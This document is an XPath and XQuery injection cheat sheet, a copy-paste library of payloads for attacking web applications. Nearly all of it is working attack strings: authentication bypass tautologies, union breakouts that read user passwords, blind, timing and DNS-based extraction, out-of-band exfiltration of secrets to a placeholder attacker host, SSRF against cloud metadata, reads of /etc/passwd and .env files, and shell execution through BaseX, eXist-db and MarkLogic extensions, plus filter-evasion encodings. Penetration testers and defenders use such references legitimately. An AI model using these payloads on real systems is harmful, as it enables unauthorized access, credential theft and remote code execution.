# Payloads & Cheat Sheet

Copy-paste library. Shown for a single-quoted string context
(`//user[name='‹HERE›']`) unless noted — swap quotes for double-quoted (Context B),
drop quotes for numeric (Context C). `‹…›` = placeholder. Keep extraction to a proof on
client targets; use your own host for OOB.

---

## Detection (fire these first)

```
'                                   # quote fault → XPath parse error?
''                                  # repairs it → confirms string literal
"                                   # double-quote context
' or '1'='1          ' or '1'='2    # boolean parity (TRUE vs FALSE)
1 or 1=1             1 or 1=2        # numeric parity
']                   ')]            # predicate / function close
count(                              # error-string fingerprint
' and string-length(name(/*))>0 and '1'='1     # always-true, safe liveness
```

## Auth bypass / set widening

```
' or '1'='1
' or ''='
' or '1'='1' or 'a'='a              # precedence-robust
x' or 1=1 or 'x'='y
admin' or '1'='1' or 'a'='a         # login as admin
admin' or 'a'='a
' or ''='
" or "1"="1                          # double-quoted
" or ""="
or 1=1                               # numeric / no quotes
' or not(1=2) or 'a'='a              # '=' tautology filtered
' or count(//user)>0 or 'a'='a
' or position()=1 or 'a'='a          # first user
```

## Predicate / union breakout (in-band read)

```
']|//*|a['                           # every element
']|//user/*|a['                      # every field of every user
']|//@*|a['                          # every attribute
']|//text()|a['                      # every text node
']|//password/text()|a['             # targeted secret
']|//user[1]/password/text()|a['     # first user's password
']|concat(//user[1]/name,':',//user[1]/password)|a['   # record in one cell
') and contains(../password,'        # pivot to sibling (match user → read pass)
') and starts-with(../password,'c
')] | //user/*[contains(*,'          # function-arg breakout
```

## Structure discovery

```
' and count(/*)=1 and '1'='1                        # root children
' and count(/*/*)=‹N› and '1'='1
' and count(//user)=‹N› and '1'='1                  # record count
' or name(/*)='‹guess›' or 'a'='a                   # root element name
' and name(/*[1]/*[‹n›])='password' and '1'='1      # nth field name
' and local-name(//user[1]/*[‹n›])='‹guess›' and '1'='1
' and count(//user[1]/@*)=‹N› and '1'='1            # attribute count
' and name(//user[1]/@*[‹n›])='role' and '1'='1
' and namespace-uri(/*)='‹guess›' or '1'='1
' and count(//comment())=‹N› and '1'='1
' and count(//user[1]/text())>0 and '1'='1
```

## Blind extraction (conditions plug into `' and ‹cond› and '1'='1`)

```
# length
string-length(//user[1]/password)=‹LEN›
string-length(//user[1]/password)>‹N›

# existence
count(//user)>0
boolean(//user[name='admin'])

# char equality
substring(//user[1]/password,‹n›,1)='‹c›'
starts-with(//user[1]/password,'‹known›‹c›')
contains(//user[1]/password,'‹c›')

# alphabet class reduction (1.0)
translate(substring(//user[1]/password,‹n›,1),'0123456789','')=''   # is digit
translate(substring(//user[1]/password,‹n›,1),'abcdefghijklmnopqrstuvwxyz','')=''  # is lower

# binary search, XPath 1.0 (substring-before index walk)
string-length(substring-before('abcdefghijklmnopqrstuvwxyz0123456789',substring(//user[1]/password,‹n›,1)))>‹mid›

# binary search, XPath 2.0+ (codepoints)
string-to-codepoints(//user[1]/password)[‹n›]>‹mid›

# regex class, 2.0+
matches(substring(//user[1]/password,‹n›,1),'[0-9a-f]')
matches(//user[1]/password,'^admin')

# conditional-error oracle (200 vs 500)
substring(//user[1]/password,‹n›,1)='‹c›' and string-length(name(/*[0 div 0]))>0
```

## Timing (2.0+)

```
' and (if(substring(//user[1]/password,‹n›,1)='‹c›') then doc('http://10.255.255.1/') else 1) and '1'='1
' and (if(‹cond›) then count((1 to 6000000)[. mod 2=0]) else 1) and '1'='1
```

## SSRF / file read / OOB (XPath 2.0+ / XQuery)

```
# SSRF
' and doc-available('http://‹internal›:‹port›/') or '1'='1
']|doc('http://169.254.169.254/latest/meta-data/')//*|a['

# OOB exfil
']|doc(concat('http://‹YOUR-HOST›/x?p=',//user[1]/password))|a['
' and doc-available(concat('http://‹YOUR-HOST›/',//user[1]/password)) or '1'='1
']|doc(concat('http://‹YOUR-HOST›/?d=',encode-for-uri(string-join(//text(),'|'))))|a['

# DNS-only exfil
' and doc-available(concat('http://',substring(//user[1]/password,1,20),'.‹ID›.oast.site/')) or '1'='1

# file read
']|unparsed-text('file:///etc/passwd')|a['
' and contains(unparsed-text('/etc/passwd'),'root:') or '1'='1
']|doc('file:///var/www/WEB-INF/web.xml')//*|a['
']|unparsed-text('file:///var/www/app/.env')|a['

# build strings without quotes
codepoints-to-string((97,100,109,105,110))          # 'admin'
```

## XQuery native-DB RCE (read-only proofs — authorized targets only)

```
# BaseX
'; import module namespace proc='http://basex.org/modules/proc'; proc:system('id')
' , proc:system('id') , '

# eXist-db
', util:eval('system:get-version()'), '
', process:execute(('/bin/sh','-c','id')), '

# MarkLogic
', xdmp:eval('xquery version "1.0-ml"; xdmp:document-get("file:///etc/passwd")'), '
', xdmp:http-get('http://‹internal›/'), '

# generic FLWOR
'] return //*
for $x in //user return concat($x/name,':',$x/password)
```

## WAF / filter bypass

```
or 1=1                                      # quotes filtered → numeric context
' or(:x:)'1'='1                             # 2.0+ comment splits 'or'
' o(:c:)r '1'='1
'%09or%09'1'='1                             # whitespace variants
%2527 or %25271%2527=%25271                 # double URL-encoded
concat('ad','min')                          # keyword split
codepoints-to-string((97,100,109,105,110))  # quote-free string (2.0+)
//*[local-name()='user']                    # dodge node-name filter
' or 2>1 or 'a'='a                          # de-signature the tautology
']|//*[true()]|a['                           # union instead of boolean OR
```

---

## XPath function matrix (what's available where)

| Function | 1.0 | 2.0+/XQuery | Use |
|---|---|---|---|
| `substring`,`string-length`,`contains`,`starts-with`,`concat` | ✅ | ✅ | extraction |
| `substring-before`/`-after`, `translate`, `normalize-space` | ✅ | ✅ | 1.0 binary search / class test |
| `count`,`position`,`last`,`name`,`local-name`,`namespace-uri` | ✅ | ✅ | structure discovery |
| `boolean`,`not`,`true`,`false` | ✅ | ✅ | oracle logic |
| `string-to-codepoints`,`codepoints-to-string` | ❌ | ✅ | numeric char search / quote-free strings |
| `lower-case`,`upper-case`,`matches`,`replace`,`tokenize` | ❌ | ✅ | regex oracle / alphabet fold |
| `doc`,`doc-available`,`collection` | ❌ | ✅ | SSRF / OOB / XML file read |
| `unparsed-text`,`unparsed-text-lines` | ❌ | ✅(3.0) | arbitrary text file read |
| `encode-for-uri`,`string-join`,`exists`,`empty` | ❌ | ✅ | OOB encoding / serialization |
| `if/then/else`,`for..return`,`some/every` | ❌ | ✅ | timing / FLWOR logic |
| `file:*`,`proc:*`,`util:eval`,`xdmp:*`,`process:execute` | ❌ | engine | file read / RCE |

## Context → payload quick ref

| Context | Confirm | Breakout |
|---|---|---|
| single-quote string | `'` err, `''` ok | `' or '1'='1` · `']|//*|a['` |
| double-quote string | `"` err | `" or "1"="1` |
| numeric | `1 or 1=1` | `or 1=1` |
| node name / step | `*`,`//*` | `*[1]` · `//*|a` |
| function arg | `')` err | `')]|//*|a[contains('x','x` |
| whole boolean (XSLT `test`) | `1=1`/`1=2` | `1=1` · `true()` |
| XQuery string | `'`+`}`/`)` err | close string → FLWOR / extension fn |
